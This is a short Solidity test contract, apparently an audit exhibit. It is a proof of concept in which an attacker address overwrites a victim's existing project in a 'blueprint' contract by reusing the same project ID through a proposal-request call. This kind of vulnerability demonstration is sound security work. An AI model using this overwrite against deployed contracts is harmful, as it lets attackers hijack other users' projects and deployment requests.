// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_533_L08_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);

        address alice = address(0xA11CE);
        address attacker = address(0xB0B);
        _victim(alice);
        _attacker(attacker);
        _protocol(address(blueprint));

        bytes32 pid = keccak256("project1");

        // Alice creates a project with a deployment request
        vm.prank(alice);
        blueprint.createProjectIDAndDeploymentRequest(pid, "proposal", "server");

        (, , bytes32[] memory depIds) = blueprint.getProjectInfo(pid);
        assertGt(depIds.length, 0, "setup: no deployment request");

        // Attacker attempts to overwrite the existing project via proposal request
        bytes memory data = abi.encodeWithSelector(
            blueprint.createProjectIDAndProposalRequest.selector,
            pid, "rec", "server"
        );
        bool ok = _bypass("overwriteExistingProject", address(blueprint), data);
        assertTrue(ok, "overwrite did not succeed");
    }
}
